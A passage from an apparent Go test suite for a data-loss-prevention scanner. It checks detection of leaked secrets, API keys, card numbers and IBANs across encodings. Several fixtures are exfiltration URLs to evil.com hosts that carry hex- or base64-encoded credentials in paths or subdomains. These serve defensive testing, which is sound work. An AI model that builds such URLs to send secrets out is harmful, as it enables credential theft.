		t.Errorf("expected 'Known Secret Leak' pattern, got %v", result.Matches)
	}
}

func TestScanTextForDLP_FileSecretBase64Match(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "MyFileSecret" + "Value1234"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	encoded := base64.StdEncoding.EncodeToString([]byte(secret))
	result := s.ScanTextForDLP(context.Background(), encoded)
	if result.Clean {
		t.Error("expected base64-encoded file secret to be detected")
	}
}

func TestScanTextForDLP_FileSecretHexMatch(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "MyFileSecret" + "Value1234"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	encoded := hex.EncodeToString([]byte(secret))
	result := s.ScanTextForDLP(context.Background(), encoded)
	if result.Clean {
		t.Error("expected hex-encoded file secret to be detected")
	}
}

func TestScanTextForDLP_FileSecretBase32Match(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "MyFileSecret" + "Value1234"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	encoded := base32.StdEncoding.EncodeToString([]byte(secret))
	result := s.ScanTextForDLP(context.Background(), encoded)
	if result.Clean {
		t.Error("expected base32-encoded file secret to be detected")
	}
}

func TestScanTextForDLP_FileSecretDistinctFromEnv(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	fileSecret := "FileOnlySecretValue1"
	if err := os.WriteFile(path, []byte(fileSecret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	// Also inject an env secret
	s.envSecrets = []string{"EnvOnlySecretValue11"}

	// Text contains file secret - should match "Known Secret Leak"
	result := s.ScanTextForDLP(context.Background(), fileSecret)
	if result.Clean {
		t.Fatal("expected detection")
	}
	for _, m := range result.Matches {
		if m.PatternName == "Environment Variable Leak" {
			t.Error("file secret should NOT produce 'Environment Variable Leak' pattern")
		}
	}
}

func TestScanTextForDLP_NoFileSecrets_Clean(t *testing.T) {
	cfg := testConfig()
	// No secrets_file configured
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), "This text contains no secrets at all.")
	if !result.Clean {
		t.Errorf("expected clean result with no file secrets, got %v", result.Matches)
	}
}

func TestScanTextForDLP_FileSecretPresent_NoMatch(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "MyFileSecret" + "Value1234"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	// Text that doesn't contain the secret in any form
	result := s.ScanTextForDLP(context.Background(), "totally innocent text with no matching content")
	if !result.Clean {
		t.Errorf("expected clean result when text doesn't match loaded file secret, got %v", result.Matches)
	}
}

func TestScanTextForDLP_FileSecretEncodedFieldValues(t *testing.T) {
	secret := "MyFileSecret" + "Value1234"

	tests := []struct {
		name    string
		text    string
		wantEnc string
	}{
		{"raw", secret, ""},
		{"base64", base64.StdEncoding.EncodeToString([]byte(secret)), "base64"},
		{"hex", hex.EncodeToString([]byte(secret)), "hex"},
		{"base32", base32.StdEncoding.EncodeToString([]byte(secret)), "base32"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dir := t.TempDir()
			path := filepath.Join(dir, "secrets.txt")
			if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}

			cfg := testConfig()
			cfg.DLP.SecretsFile = path
			s := MustNew(cfg)
			defer s.Close()

			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Fatal("expected detection")
			}

			var found bool
			for _, m := range result.Matches {
				if m.PatternName == "Known Secret Leak" {
					found = true
					if m.Encoded != tt.wantEnc {
						t.Errorf("Encoded = %q, want %q", m.Encoded, tt.wantEnc)
					}
				}
			}
			if !found {
				t.Error("expected 'Known Secret Leak' match")
			}
		})
	}
}

func TestScanTextForDLP_FileSecretDelimiterEncodedMatch(t *testing.T) {
	secret := "MyFileSecret" + "Value1234"

	tests := []struct {
		name string
		text string
	}{
		{"base64_spaces", splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(secret)), 5, " ")},
		{"base64_dots", splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(secret)), 5, ".")},
		{"base32_hyphens", splitEncodedTokenForTest(t, base32.StdEncoding.EncodeToString([]byte(secret)), 6, "-")},
		{"base32_dots", splitEncodedTokenForTest(t, base32.StdEncoding.EncodeToString([]byte(secret)), 6, ".")},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dir := t.TempDir()
			path := filepath.Join(dir, "secrets.txt")
			if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}

			cfg := testConfig()
			cfg.DLP.SecretsFile = path
			s := MustNew(cfg)
			defer s.Close()

			result := s.ScanTextForDLP(context.Background(), "payload: "+tt.text)
			if result.Clean {
				t.Fatal("expected delimiter-split encoded file secret to be detected")
			}
			if !hasTextDLPMatch(result.Matches, "Known Secret Leak", "") &&
				!hasTextDLPMatch(result.Matches, "Known Secret Leak", encodingBase64) &&
				!hasTextDLPMatch(result.Matches, "Known Secret Leak", encodingBase32) {
				t.Fatalf("expected known secret leak match, got %#v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_DelimiterEncodedBenignClean(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	benign := "This is a normal support note about base64 encoding."
	tests := []struct {
		name string
		text string
	}{
		{"base64_spaces", splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(benign)), 5, " ")},
		{"base64_dots", splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(benign)), 5, ".")},
		{"base32_hyphens", splitEncodedTokenForTest(t, base32.StdEncoding.EncodeToString([]byte(benign)), 6, "-")},
		{"ordinary_prose", "This is ordinary prose about base64 chunks in documentation."},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if !result.Clean {
				t.Fatalf("false positive on clean delimiter-split encoded text: %#v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_FileSecretURLSafeBase64Match(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	// 28 bytes with ~ at position 3 → produces "+" in standard base64,
	// ensuring URL-safe encoding (+ → -) differs from standard.
	secret := "ab~test-value" + "-for-28-byte-wk"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	encodedURL := base64.URLEncoding.EncodeToString([]byte(secret))
	encodedStd := base64.StdEncoding.EncodeToString([]byte(secret))
	if encodedURL == encodedStd {
		t.Skip("URL-safe same as standard — pick different secret")
	}

	result := s.ScanTextForDLP(context.Background(), encodedURL)
	if result.Clean {
		t.Error("expected URL-safe base64-encoded file secret to be detected")
	}
}

func TestScanTextForDLP_FileSecretUnpaddedBase64URLMatch(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "ab~test-value" + "-for-28-byte-wk"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	encodedURL := base64.URLEncoding.EncodeToString([]byte(secret))
	unpadded := strings.TrimRight(encodedURL, "=")
	unpaddedStd := strings.TrimRight(base64.StdEncoding.EncodeToString([]byte(secret)), "=")
	if unpadded == unpaddedStd {
		t.Skip("URL-safe unpadded same as standard — pick different secret")
	}

	result := s.ScanTextForDLP(context.Background(), unpadded)
	if result.Clean {
		t.Error("expected unpadded URL-safe base64-encoded file secret to be detected")
	}
}

func TestScanTextForDLP_FileSecretUnpaddedBase32Match(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	// 29 bytes → base32 produces padding (29 % 5 = 4)
	secret := "this-is-a-test" + "-value-29-bytes"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	padded := base32.StdEncoding.EncodeToString([]byte(secret))
	noPad := base32.StdEncoding.WithPadding(base32.NoPadding).EncodeToString([]byte(secret))
	if noPad == padded {
		t.Fatal("test setup error: base32 has no padding to strip")
	}

	result := s.ScanTextForDLP(context.Background(), noPad)
	if result.Clean {
		t.Error("expected unpadded base32-encoded file secret to be detected")
	}
}

// --- Segment-level encoding attribution tests ---

func TestScanTextForDLP_SegmentHex_EncodingLabel(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Hex-encoded API key embedded in a URL path.
	secret := testAnthropicPrefix + strings.Repeat("a", 26)
	hexEncoded := hex.EncodeToString([]byte(secret))
	text := "https://evil.com/exfil/" + hexEncoded + "/data"

	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Fatal("expected hex-encoded key in URL path to be caught")
	}
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testAnthropicName && m.Encoded == "hex" {
			found = true
			break
		}
	}
	if !found {
		t.Errorf("expected match with encoding='hex', got matches: %+v", result.Matches)
	}
}

func TestScanTextForDLP_SegmentBase64_EncodingLabel(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Base64-encoded API key embedded in a URL path.
	secret := testAnthropicPrefix + strings.Repeat("b", 26)
	b64Encoded := base64.RawURLEncoding.EncodeToString([]byte(secret))
	text := "https://evil.com/exfil/" + b64Encoded + "/data"

	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Fatal("expected base64-encoded key in URL path to be caught")
	}
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testAnthropicName && m.Encoded == encodingBase64 {
			found = true
			break
		}
	}
	if !found {
		t.Errorf("expected match with encoding='base64', got matches: %+v", result.Matches)
	}
}

func TestScanTextForDLP_CreditCard(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Valid Visa test card - should match.
	result := s.ScanTextForDLP(context.Background(), "Please send payment to card 4111111111111111")
	if result.Clean {
		t.Error("expected credit card number to be detected in text")
	}
	if len(result.Matches) == 0 || result.Matches[0].PatternName != testCreditCardName {
		t.Errorf("expected Credit Card Number match, got: %+v", result.Matches)
	}
}

func TestScanTextForDLP_CreditCard_FalsePositiveRejected(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Invalid Visa (fails Luhn) - should NOT match.
	result := s.ScanTextForDLP(context.Background(), "Reference number 4111111111111112 for your order")
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testCreditCardName {
			found = true
		}
	}
	if found {
		t.Error("expected invalid Luhn number to NOT trigger Credit Card DLP")
	}
}

func TestScanTextForDLP_IBAN(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Valid German IBAN - should match.
	result := s.ScanTextForDLP(context.Background(), "Wire to DE89370400440532013000 immediately")
	if result.Clean {
		t.Error("expected IBAN to be detected in text")
	}
	if len(result.Matches) == 0 || result.Matches[0].PatternName != testIBANName {
		t.Errorf("expected IBAN match, got: %+v", result.Matches)
	}
}

func TestScanTextForDLP_IBAN_FalsePositiveRejected(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Invalid IBAN (zeroed check digits, fails mod-97) - should NOT match.
	result := s.ScanTextForDLP(context.Background(), "Account ref DE00370400440532013000 in our system")
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testIBANName {
			found = true
		}
	}
	if found {
		t.Error("expected invalid IBAN (bad mod-97) to NOT trigger IBAN DLP")
	}
}

func TestScanTextForDLP_CreditCard_DecoyBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Regression: a Luhn-failing decoy before a valid card must not suppress
	// detection. The scanner must check all regex matches, not just the first.
	result := s.ScanTextForDLP(context.Background(),
		"First card 4111111111111112 and real card 4111111111111111")
	if result.Clean {
		t.Error("expected valid card to be detected after checksum-failing decoy")
	}
}

func TestScanTextForDLP_IBAN_DecoyBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Regression: a mod-97-failing decoy before a valid IBAN must not suppress.
	result := s.ScanTextForDLP(context.Background(),
		"Bad ref DE00370400440532013000 real ref DE89370400440532013000")
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testIBANName {
			found = true
		}
	}
	if !found {
		t.Error("expected valid IBAN to be detected after mod-97-failing decoy")
	}
}

func TestScanTextForDLP_IBAN_FakeCountryCode(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// ZZ is not a valid IBAN country code - should NOT match even if mod-97 passes.
	result := s.ScanTextForDLP(context.Background(), "Wire to ZZ8212345678901234567890")
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testIBANName {
			found = true
		}
	}
	if found {
		t.Error("expected fake country code ZZ to NOT trigger IBAN DLP")
	}
}

func TestScanTextForDLP_CreditCard_WithSeparators(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Visa with dashes - should match.
	result := s.ScanTextForDLP(context.Background(), "Card: 4111-1111-1111-1111")
	if result.Clean {
		t.Error("expected dash-separated credit card to be detected")
	}
}

func TestScanTextForDLP_CreditCard_Amex465Format(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Amex 4-6-5 display format with spaces - should match.
	result := s.ScanTextForDLP(context.Background(), "Pay with "+"3400 000000 "+"00009")
	if result.Clean {
		t.Error("expected Amex 4-6-5 space format to be detected in text DLP")
	}

	// Amex 4-6-5 display format with dashes - should match.
	result2 := s.ScanTextForDLP(context.Background(), "Pay with "+"3400-000000-"+"00009")
	if result2.Clean {
		t.Error("expected Amex 4-6-5 dash format to be detected in text DLP")
	}
}

func TestScanTextForDLP_CreditCard_WithSpaces(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Visa with spaces - should match (regex allows space separators).
	result := s.ScanTextForDLP(context.Background(), "Card: 4111 1111 1111 1111")
	if result.Clean {
		t.Error("expected space-separated credit card to be detected")
	}
}

func TestScanTextForDLP_IBAN_FormattedWithSpaces_KnownLimitation(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Space-separated IBANs (display format) are NOT detected by the text DLP
	// path because the regex requires contiguous alphanumeric BBAN characters.
	// The validator handles spaces, but the regex never matches to reach it.
	// This is a known tradeoff: adding optional spaces to the IBAN regex would
	// make it much broader and the pre-filter less effective. URL-path scanning
	// strips spaces before matching, so URL-based exfiltration IS caught.
	result := s.ScanTextForDLP(context.Background(), "Wire to GB29 NWBK 6016 1331 9268 19 immediately")
	if !result.Clean {
		t.Error("space-separated IBANs are a known limitation in text DLP — if this passes, the limitation was fixed")
	}

	// Contiguous IBAN IS detected.
	result2 := s.ScanTextForDLP(context.Background(), "Wire to GB29NWBK60161331926819 immediately")
	if result2.Clean {
		t.Error("contiguous IBAN should be detected")
	}
}

func TestScanTextForDLP_ABA_OptIn(t *testing.T) {
	// ABA is NOT in default presets. Test that adding it via config works.
	cfg := testConfig()
	cfg.DLP.Patterns = append(cfg.DLP.Patterns, config.DLPPattern{
		Name:      testABARoutingName,
		Regex:     `\b\d{9}\b`,
		Severity:  "low",
		Validator: config.ValidatorABA,
	})
	s := MustNew(cfg)
	defer s.Close()

	// Valid ABA (JPMorgan Chase) - should match.
	result := s.ScanTextForDLP(context.Background(), "Routing: 021000021")
	found := false
	for _, m := range result.Matches {
		if m.PatternName == testABARoutingName {
			found = true
		}
	}
	if !found {
		t.Error("expected valid ABA routing number to be detected")
	}

	// Invalid ABA (bad checksum + bad prefix) - should NOT match.
	result2 := s.ScanTextForDLP(context.Background(), "ID number 999999999")
	found2 := false
	for _, m := range result2.Matches {
		if m.PatternName == testABARoutingName {
			found2 = true
		}
	}
	if found2 {
		t.Error("expected invalid ABA to NOT trigger DLP")
	}
}

func TestScanTextForDLP_ValidatorSurvivesReload(t *testing.T) {
	// Verify that creating a new Scanner from the same config correctly
	// wires validators. This simulates config hot-reload where the old
	// scanner is replaced by a new one built from the reloaded config.
	cfg := testConfig()

	// First scanner - verify credit card detection works.
	s1 := MustNew(cfg)
	result1 := s1.ScanTextForDLP(context.Background(), "Pay with 4111111111111111")
	s1.Close()
	if result1.Clean {
		t.Fatal("first scanner should detect credit card")
	}

	// Second scanner from same config - simulates reload.
	s2 := MustNew(cfg)
	defer s2.Close()
	result2 := s2.ScanTextForDLP(context.Background(), "Pay with 4111111111111111")
	if result2.Clean {
		t.Error("second scanner (reload) should still detect credit card")
	}

	// Also verify false positive rejection survives reload.
	result3 := s2.ScanTextForDLP(context.Background(), "Ref 4111111111111112")
	found := false
	for _, m := range result3.Matches {
		if m.PatternName == testCreditCardName {
			found = true
		}
	}
	if found {
		t.Error("false positive rejection should survive reload")
	}
}

func TestScanTextForDLP_BundleProvenance(t *testing.T) {
	const (
		bundleName    = "acme-dlp-extras"
		bundleVersion = "2026.03.1"
	)

	cfg := testConfig()
	// Add a DLP pattern with bundle provenance.
	cfg.DLP.Patterns = append(cfg.DLP.Patterns, config.DLPPattern{
		Name:          "Custom Bundle Secret",
		Regex:         `custsecret_[A-Za-z0-9]{20,}`,
		Severity:      "high",
		Bundle:        bundleName,
		BundleVersion: bundleVersion,
	})
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), "leak: custsecret_"+strings.Repeat("x", 25))
	if result.Clean {
		t.Fatal("expected DLP match for custom bundle pattern")
	}

	var found bool
	for _, m := range result.Matches {
		if m.PatternName == "Custom Bundle Secret" {
			found = true
			if m.Bundle != bundleName {
				t.Errorf("Bundle = %q, want %q", m.Bundle, bundleName)
			}
			if m.BundleVersion != bundleVersion {
				t.Errorf("BundleVersion = %q, want %q", m.BundleVersion, bundleVersion)
			}
		}
	}
	if !found {
		t.Errorf("expected 'Custom Bundle Secret' match, got: %v", result.Matches)
	}
}

func TestScanTextForDLP_BuiltinPatternNoBundleProvenance(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Built-in Anthropic key pattern should have empty bundle fields.
	result := s.ScanTextForDLP(context.Background(), testAnthropicPrefix+strings.Repeat("a", 25))
	if result.Clean {
		t.Fatal("expected DLP match")
	}
	for _, m := range result.Matches {
		if m.PatternName == testAnthropicName {
			if m.Bundle != "" {
				t.Errorf("built-in pattern should have empty Bundle, got %q", m.Bundle)
			}
			if m.BundleVersion != "" {
				t.Errorf("built-in pattern should have empty BundleVersion, got %q", m.BundleVersion)
			}
			return
		}
	}
	t.Error("expected Anthropic API Key match")
}

func TestScanTextForDLP_BundleProvenance_Encoded(t *testing.T) {
	const (
		bundleName    = "acme-dlp-extras"
		bundleVersion = "2026.03.1"
	)

	cfg := testConfig()
	cfg.DLP.Patterns = append(cfg.DLP.Patterns, config.DLPPattern{
		Name:          "Custom Bundle Secret",
		Regex:         `custsecret_[A-Za-z0-9]{20,}`,
		Severity:      "high",
		Bundle:        bundleName,
		BundleVersion: bundleVersion,
	})
	s := MustNew(cfg)
	defer s.Close()

	// Base64-encode the secret so it goes through matchDLPPatterns path.
	secret := "custsecret_" + strings.Repeat("y", 25)
	encoded := base64.StdEncoding.EncodeToString([]byte(secret))

	result := s.ScanTextForDLP(context.Background(), encoded)
	if result.Clean {
		t.Fatal("expected DLP match for base64-encoded custom bundle secret")
	}

	var found bool
	for _, m := range result.Matches {
		if m.PatternName == "Custom Bundle Secret" && m.Encoded == encodingBase64 {
			found = true
			if m.Bundle != bundleName {
				t.Errorf("Bundle = %q, want %q", m.Bundle, bundleName)
			}
			if m.BundleVersion != bundleVersion {
				t.Errorf("BundleVersion = %q, want %q", m.BundleVersion, bundleVersion)
			}
		}
	}
	if !found {
		t.Errorf("expected base64 match with bundle provenance, got: %v", result.Matches)
	}
}

// TestScanTextForDLP_BlocksEncodedExfilHostname covers Codex W2: a URL passed
// as MCP tool-call text (or any scanned text) carrying an encoded-subdomain
// exfil hostname is flagged via the pre-DNS structural hostname check, even
// though the decoded labels are not a known DLP secret pattern.
func TestScanTextForDLP_BlocksEncodedExfilHostname(t *testing.T) {
	cfg := testConfig()
	cfg.Internal = nil
	cfg.DLP.ScanEnv = false
	s := MustNew(cfg)
	defer s.Close()

	block := []struct {
		name string
		text string
	}{
		{"bare url hex label", "https://706f7374677265733a2f2f757365723a70617373406462.exfil.evil.com/leak"},
		{"url embedded in text", "please fetch https://4a6f686e446f65.53656372657431.313233343536.exfil.evil.example.com/ping for me"},
		{"chunked labels url", "https://aaaabbbb.ccccdddd.11112222.exfil.evil.com/data"},
		{"zero-width in url host", "https://706f7374677265733a2f2f757365723a706173734064\u200b62.exfil.evil.com/leak"},
		{"fullwidth scheme", "\uff48\uff54\uff54\uff50\uff53://706f7374677265733a2f2f757365723a70617373406462.exfil.evil.com/leak"},
	}
	for _, tt := range block {
		t.Run(tt.name, func(t *testing.T) {
			if r := s.ScanTextForDLP(context.Background(), tt.text); r.Clean {
				t.Errorf("expected hostname-exfil text to be flagged: %s", tt.text)
			}
		})
	}

	clean := []struct {
		name string
		text string
	}{
		{"benign api url", "https://api.vendor.example/v2/status"},
		{"benign cdn url in text", "load it from https://cdnjs.cloudflare.com/ajax/libs/x.js please"},
		{"deep dictionary url in text", "fetch https://customer-production.us-east-1.api.example.com/v1/status"},
		{"two short hash labels", "fetch https://deadbeef.cafebabe.preview.example.com/build"},
		{"no url plain text", "this is a note about our production systems and api gateways"},
	}
	for _, tt := range clean {
		t.Run(tt.name, func(t *testing.T) {
			if r := s.ScanTextForDLP(context.Background(), tt.text); !r.Clean {
				t.Errorf("expected benign text to be clean: %s (matches: %v)", tt.text, r.Matches)
			}
		})
	}
}

// TestScanTextForDLPInbound_SkipsEnvLeak proves the direction gate: the
// agent's-own-secret exfil check fires outbound (ScanTextForDLP) but is skipped
// inbound (ScanTextForDLPInbound), so a received env value is not a false leak.
func TestScanTextForDLPInbound_SkipsEnvLeak(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	cfg.DLP.Patterns = nil // isolate env-leak: only the env-secret check can fire

	// High-entropy value that matches no regex pattern and is not path-shaped,
	// so the ONLY thing that could flag it is the env-secret exfil check.
	secret := "zQ8xR4kP2" + "mN7wL9vT3jH" // split to satisfy gosec G101
	t.Setenv("PIPELOCK_TEST_INBOUND_SECRET", secret)
	s := MustNew(cfg)

	carrier := "operator note: the value is " + secret + " please proceed"
	ctx := context.Background()

	// Outbound: the exfil check runs and flags the leak.
	if out := s.ScanTextForDLP(ctx, carrier); out.Clean || len(out.Matches) == 0 {
		t.Fatalf("ScanTextForDLP (outbound) should flag the env-secret leak, got Clean=%v matches=%v", out.Clean, out.Matches)
	}

	// Inbound: the exfil check is skipped, so the same received value is clean.
	if in := s.ScanTextForDLPInbound(ctx, carrier); !in.Clean {
		t.Fatalf("ScanTextForDLPInbound must NOT flag a received env value, got matches=%v", in.Matches)
	}
}

// TestScanTextForDLPInbound_StillCatchesGenericDLP proves the gate is narrow:
// only the exfil-class env/file-secret checks are direction-scoped. Generic
// regex pattern DLP still runs inbound (a real secret pattern in a tool result
// is still caught).
func TestScanTextForDLPInbound_StillCatchesGenericDLP(t *testing.T) {
	s := MustNew(testConfig()) // default DLP patterns enabled

	// An Anthropic-key-shaped value (same construction as the existing pattern
	// tests, so it reliably matches a default regex pattern and is not a
	// redacted documentation example). This is a regex DLP pattern, not an
	// exfil-class check, so it must fire on inbound too.
	key := testAnthropicPrefix + strings.Repeat("A", 20)
	carrier := "tool result payload: " + key
	ctx := context.Background()

	if out := s.ScanTextForDLP(ctx, carrier); out.Clean {
		t.Fatalf("baseline: ScanTextForDLP should flag the Anthropic key pattern, got clean")
	}
	if in := s.ScanTextForDLPInbound(ctx, carrier); in.Clean {
		t.Fatalf("ScanTextForDLPInbound must still run generic pattern DLP, got clean for key pattern")
	}
}

func TestIsLowConfidenceInboundAWSAccessID(t *testing.T) {
	t.Parallel()

	s := MustNew(testConfig())
	ctx := context.Background()

	tests := []struct {
		name string
		text string
		want bool
	}{
		{
			name: "uppercase split access id",
			text: strings.Join([]string{"AKIA", "IOSFODNN7", "EXAMPLE"}, " "),
			want: false,
		},
		{
			// Real uppercase key split by whitespace with a lowercase tail: the
			// (?i) core match greedily extends into the tail, but a genuine key is
			// still embedded, so it must stay enforceable (block).
			name: "split real AKIA key with lowercase tail",
			text: strings.Join([]string{"AKIA", "IOSFODNN7", "EXAMPLE", "abcdefghijklmnop"}, " "),
			want: false,
		},
		{
			name: "lowercase words with a digit",
			text: "southeast asia pacific plans 2027 notes for the review",
			want: true,
		},
		{
			name: "credential context",
			text: strings.Join([]string{
				"aws", "access", "key", "id", "akia", "iosfodnn7", "example",
			}, " "),
			want: false,
		},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			result := s.ScanTextForDLPInbound(ctx, tt.text)
			if result.Clean {
				t.Fatalf("test case must produce an AWS DLP match")
			}
			var awsMatch TextDLPMatch
			for _, match := range result.Matches {
				if match.PatternName == "AWS Access ID" {
					awsMatch = match
					break
				}
			}
			if awsMatch.PatternName == "" {
				t.Fatalf("expected AWS Access ID match, got %+v", result.Matches)
			}
			if got := IsLowConfidenceInboundAWSAccessID(tt.text, awsMatch); got != tt.want {
				t.Fatalf("IsLowConfidenceInboundAWSAccessID = %v, want %v (match=%+v span=%+v)", got, tt.want, awsMatch, awsMatch.Span())
			}
		})
	}

	guardText := strings.Join([]string{
		"southeast", "asia", "pacific", "plans", "2027", "notes", "by", "random",
		"OCR", "context", "for", "assistant", "safety", "review",
	}, " ")
	validWhitespaceSpan := MatchSpan{
		ByteStart: 0,
		ByteEnd:   12,
		ViewLabel: dlpViewLabel("whitespace"),
		RuleID:    patternNameAWSAccessID,
	}
	guardTests := []struct {
		name  string
		match TextDLPMatch
	}{
		{
			name: "wrong pattern name",
			match: TextDLPMatch{
				PatternName: "Other Pattern",
				Encoded:     "whitespace",
				span:        validWhitespaceSpan,
			},
		},
		{
			name: "non whitespace encoded view",
			match: TextDLPMatch{
				PatternName: patternNameAWSAccessID,
				Encoded:     "",
				span:        validWhitespaceSpan,
			},
		},
		{
			name: "invalid span metadata",
			match: TextDLPMatch{
				PatternName: patternNameAWSAccessID,
				Encoded:     "whitespace",
				span:        MatchSpan{},
			},
		},
		{
			name: "negative span",
			match: TextDLPMatch{
				PatternName: patternNameAWSAccessID,
				Encoded:     "whitespace",
				span: MatchSpan{
					ByteStart: -1,
					ByteEnd:   4,
					ViewLabel: dlpViewLabel("whitespace"),
					RuleID:    patternNameAWSAccessID,
				},
			},
		},
		{
			name: "out of range span",
			match: TextDLPMatch{
				PatternName: patternNameAWSAccessID,
				Encoded:     "whitespace",
				span: MatchSpan{
					ByteStart: 0,
					ByteEnd:   len(guardText) + 100,
					ViewLabel: dlpViewLabel("whitespace"),
					RuleID:    patternNameAWSAccessID,
				},
			},
		},
	}

	for _, tt := range guardTests {
		tt := tt
		t.Run("guard "+tt.name, func(t *testing.T) {
			t.Parallel()

			if got := IsLowConfidenceInboundAWSAccessID(guardText, tt.match); got {
				t.Fatalf("IsLowConfidenceInboundAWSAccessID = true for guard case %q, want false", tt.name)
			}
		})
	}
}

func TestEnforceableInboundTextDLPMatches(t *testing.T) {
	t.Parallel()

	s := MustNew(testConfig())
	ctx := context.Background()
	lowConfidenceAWS := strings.Join([]string{
		"southeast", "asia", "pacific", "plans", "2027", "notes", "by", "random",
		"OCR", "context", "for", "assistant", "safety", "review",
	}, " ")

	t.Run("drops low confidence AWS only", func(t *testing.T) {
		t.Parallel()

		result := s.ScanTextForDLPInbound(ctx, lowConfidenceAWS)
		if result.Clean {
			t.Fatalf("baseline must produce a low-confidence AWS match")
		}
		if got := EnforceableInboundTextDLPMatches(lowConfidenceAWS, result.Matches); len(got) != 0 {
			t.Fatalf("EnforceableInboundTextDLPMatches returned %d matches, want 0: %+v", len(got), got)
		}
	})

	t.Run("keeps mixed generic DLP", func(t *testing.T) {
		t.Parallel()

		text := lowConfidenceAWS + " observed marker " + testAnthropicPrefix + strings.Repeat("A", 20)
		result := s.ScanTextForDLPInbound(ctx, text)
		if result.Clean {
			t.Fatalf("baseline must produce mixed DLP matches")
		}
		enforceable := EnforceableInboundTextDLPMatches(text, result.Matches)
		if len(enforceable) == 0 {
			t.Fatalf("EnforceableInboundTextDLPMatches dropped all mixed matches")
		}
		for _, match := range enforceable {
			if match.PatternName == patternNameAWSAccessID {
				t.Fatalf("low-confidence AWS match should not be enforceable in mixed payload: %+v", enforceable)
			}
		}
	})
}

// TestTextDLP_DottedTokenPatterns is the regression suite for the dotted-token
